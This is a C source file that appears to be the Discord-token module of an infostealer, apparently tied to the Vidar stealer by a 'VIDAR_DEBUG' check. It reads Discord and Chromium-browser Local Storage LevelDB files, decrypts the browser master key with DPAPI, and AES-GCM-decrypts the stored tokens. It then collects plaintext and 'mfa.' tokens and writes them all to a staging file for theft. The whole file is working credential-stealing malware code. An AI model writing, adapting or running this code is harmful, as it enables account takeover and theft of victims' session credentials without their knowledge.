#include "discord.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <bcrypt.h>
#include <wincrypt.h>

#include "util.h"

#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "crypt32.lib")

#define MAX_TOKENS 512
#define TOKEN_MAX 256

static char g_tokens[MAX_TOKENS][TOKEN_MAX];
static int g_count;

static int token_exists(const char *t) {
    for (int i = 0; i < g_count; ++i)
        if (_stricmp(g_tokens[i], t) == 0) return 1;
    return 0;
}

static void token_add(const char *t) {
    if (!t || !*t || g_count >= MAX_TOKENS) return;
    if (strlen(t) >= TOKEN_MAX) return;
    if (token_exists(t)) return;
    snprintf(g_tokens[g_count++], TOKEN_MAX, "%s", t);
}

static int is_word(int c) {
    return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
           (c >= '0' && c <= '9') || c == '_' || c == '-';
}

/* mfa.<80+> or (MT|OD)<22-24>.<6>.<25-110> */
static void scan_plaintext(const unsigned char *data, size_t len) {
    for (size_t i = 0; i + 4 < len; ++i) {
        if (memcmp(data + i, "mfa.", 4) == 0) {
            size_t j = i + 4;
            while (j < len && is_word(data[j])) ++j;
            if (j - (i + 4) >= 80) {
                char buf[TOKEN_MAX];
                size_t n = j - i < TOKEN_MAX - 1 ? j - i : TOKEN_MAX - 1;
                memcpy(buf, data + i, n);
                buf[n] = 0;
                token_add(buf);
            }
        }
        if ((data[i] == 'M' || data[i] == 'O') && i + 1 < len &&
            ((data[i] == 'M' && data[i + 1] == 'T') || (data[i] == 'O' && data[i + 1] == 'D'))) {
            size_t j = i + 2;
            while (j < len && is_word(data[j])) ++j;
            size_t a = j - (i + 2);
            if (a < 22 || a > 24 || j >= len || data[j] != '.') continue;
            size_t k = j + 1;
            while (k < len && is_word(data[k])) ++k;
            if (k - (j + 1) != 6 || k >= len || data[k] != '.') continue;
            size_t m = k + 1;
            while (m < len && is_word(data[m])) ++m;
            size_t c = m - (k + 1);
            if (c < 25 || c > 110) continue;
            char buf[TOKEN_MAX];
            size_t n = m - i < TOKEN_MAX - 1 ? m - i : TOKEN_MAX - 1;
            memcpy(buf, data + i, n);
            buf[n] = 0;
            token_add(buf);
        }
    }
}

/* ---- crypto helpers ---- */
static int b64_decode(const char *in, size_t inlen, unsigned char *out, DWORD outcap, DWORD *outlen) {
    char *tmp = (char *)malloc(inlen + 1);
    if (!tmp) return 0;
    memcpy(tmp, in, inlen);
    tmp[inlen] = 0;
    DWORD n = outcap;
    int ok = CryptStringToBinaryA(tmp, 0, CRYPT_STRING_BASE64, out, &n, NULL, NULL) != 0;
    free(tmp);
    if (ok) *outlen = n;
    return ok;
}

static int gcm_decrypt_raw(const unsigned char key[32], const unsigned char *nonce,
                           const unsigned char *ct, ULONG ctlen, const unsigned char *tag,
                           unsigned char *out, ULONG outcap) {
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE kh = NULL;
    int ok = 0;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0) < 0) return 0;
    if (BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                          sizeof(BCRYPT_CHAIN_MODE_GCM), 0) < 0) goto done;
    if (BCryptGenerateSymmetricKey(alg, &kh, NULL, 0, (PUCHAR)key, 32, 0) < 0) goto done;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
    BCRYPT_INIT_AUTH_MODE_INFO(info);
    info.pbNonce = (PUCHAR)nonce;
    info.cbNonce = 12;
    info.pbTag = (PUCHAR)tag;
    info.cbTag = 16;
    ULONG written = 0;
    ok = BCryptDecrypt(kh, (PUCHAR)ct, ctlen, &info, NULL, 0, out, outcap, &written, 0) >= 0;
    if (ok) out[written < outcap ? written : outcap - 1] = 0;
done:
    if (kh) BCryptDestroyKey(kh);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static int load_v10_key(const char *local_state, unsigned char key[32]) {
    unsigned char *raw = NULL;
    size_t len = 0;
    if (!util_read_file(local_state, &raw, &len)) return 0;
    raw[len] = 0;
    char *p = strstr((char *)raw, "\"encrypted_key\"");
    if (!p) { free(raw); return 0; }
    p = strchr(p, ':');
    if (!p) { free(raw); return 0; }
    ++p;
    while (*p == ' ' || *p == '\t') ++p;
    if (*p != '"') { free(raw); return 0; }
    ++p;
    char *end = strchr(p, '"');
    if (!end) { free(raw); return 0; }
    *end = 0;

    unsigned char blob[512];
    DWORD bloblen = 0;
    int ok = 0;
    if (b64_decode(p, strlen(p), blob, sizeof blob, &bloblen) && bloblen > 5 &&
        memcmp(blob, "DPAPI", 5) == 0) {
        DATA_BLOB in = {bloblen - 5, blob + 5}, out = {0, NULL};
        if (CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out) && out.cbData >= 32) {
            memcpy(key, out.pbData, 32);
            ok = 1;
        }
        if (out.pbData) LocalFree(out.pbData);
    }
    free(raw);
    return ok;
}

static void scan_encrypted(const unsigned char *data, size_t len,
                           const unsigned char key[32], int have_key) {
    if (!have_key) return;
    for (size_t i = 0; i + 14 < len; ++i) {
        if (memcmp(data + i, "\"dQw4w9WgXcQ:", 13) != 0) continue;
        size_t j = i + 13;
        if (data[j] == '"') ++j;
        size_t start = j;
        while (j < len && data[j] != '"' && data[j] != '\r' && data[j] != '\n') ++j;
        size_t b64len = j - start;
        if (getenv("VIDAR_DEBUG")) printf("[dbg] encrypted token b64len=%zu\n", b64len);
        if (b64len < 40 || b64len > 400) continue;
        unsigned char blob[512];
        DWORD bloblen = 0;
        if (!b64_decode((const char *)data + start, b64len, blob, sizeof blob, &bloblen)) continue;
        /* Discord/Chromium Local Storage: nonce(12) | ciphertext | tag(16) */
        if (bloblen <= 28) continue;
        unsigned char plain[512];
        if (gcm_decrypt_raw(key, blob, blob + 12, bloblen - 28, blob + bloblen - 16,
                            plain, sizeof plain)) {
            if (getenv("VIDAR_DEBUG")) printf("[dbg] decrypted: %s\n", (char *)plain);
            scan_plaintext(plain, strlen((char *)plain));
            /* some tokens are stored without satisfying the strict regex */
            if (strlen((char *)plain) > 20) token_add((char *)plain);
        }
    }
}

static void scan_leveldb(const char *dir, const char *local_state) {
    unsigned char key[32];
    int have_key = local_state && load_v10_key(local_state, key);
    char pattern[MAX_PATH];
    snprintf(pattern, sizeof pattern, "%s\\*", dir);
    WIN32_FIND_DATAA fd;
    HANDLE h = FindFirstFileA(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE) return;
    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        const char *ext = strrchr(fd.cFileName, '.');
        if (!ext) continue;
        if (_stricmp(ext, ".log") != 0 && _stricmp(ext, ".ldb") != 0 &&
            _stricmp(ext, ".sqlite") != 0) continue;
        char full[MAX_PATH];
        util_join(full, sizeof full, dir, fd.cFileName);
        unsigned char *data = NULL;
        size_t len = 0;
        if (!util_read_file(full, &data, &len)) continue;
        if (len > 64u * 1024 * 1024) { free(data); continue; }
        scan_plaintext(data, len);
        scan_encrypted(data, len, key, have_key);
        free(data);
    } while (FindNextFileA(h, &fd));
    FindClose(h);
}

static void scan_app(const char *root, const char *staging) {
    if (!util_exists(root)) return;
    char storage[MAX_PATH], state[MAX_PATH];
    snprintf(storage, sizeof storage, "%s\\Local Storage\\leveldb", root);
    snprintf(state, sizeof state, "%s\\Local State", root);
    if (util_exists(storage)) scan_leveldb(storage, state);
}

int discord_dump(const char *staging) {
    g_count = 0;
    char p[MAX_PATH];

    const char *apps[] = {
        "%APPDATA%\\discord", "%APPDATA%\\discordcanary", "%APPDATA%\\discordptb",
        "%LOCALAPPDATA%\\Discord", "%LOCALAPPDATA%\\discordcanary", NULL,
    };
    for (int i = 0; apps[i]; ++i) {
        util_expand(apps[i], p, sizeof p);
        scan_app(p, staging);
    }

    const char *browsers[] = {
        "%LOCALAPPDATA%\\Google\\Chrome\\User Data",
        "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data",
        "%LOCALAPPDATA%\\BraveSoftware\\Brave-Browser\\User Data",
        "%LOCALAPPDATA%\\Yandex\\YandexBrowser\\User Data",
        NULL,
    };
    for (int i = 0; browsers[i]; ++i) {
        util_expand(browsers[i], p, sizeof p);
        if (!util_exists(p)) continue;
        char state[MAX_PATH];
        snprintf(state, sizeof state, "%s\\Local State", p);
        char pattern[MAX_PATH];
        snprintf(pattern, sizeof pattern, "%s\\*", p);
        WIN32_FIND_DATAA fd;
        HANDLE h = FindFirstFileA(pattern, &fd);
        if (h == INVALID_HANDLE_VALUE) continue;
        do {
            if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
            if (strcmp(fd.cFileName, ".") == 0 || strcmp(fd.cFileName, "..") == 0) continue;
            char storage[MAX_PATH];
            snprintf(storage, sizeof storage, "%s\\%s\\Local Storage\\leveldb", p, fd.cFileName);
            if (util_exists(storage)) scan_leveldb(storage, state);
        } while (FindNextFileA(h, &fd));
        FindClose(h);
    }

    if (!g_count) return 0;
    char out[MAX_PATH];
    snprintf(out, sizeof out, "%s\\discord.txt", staging);
    FILE *f = fopen(out, "wb");
    if (!f) return 0;
    for (int i = 0; i < g_count; ++i) fprintf(f, "%s\n", g_tokens[i]);
    fclose(f);
    return g_count;
}
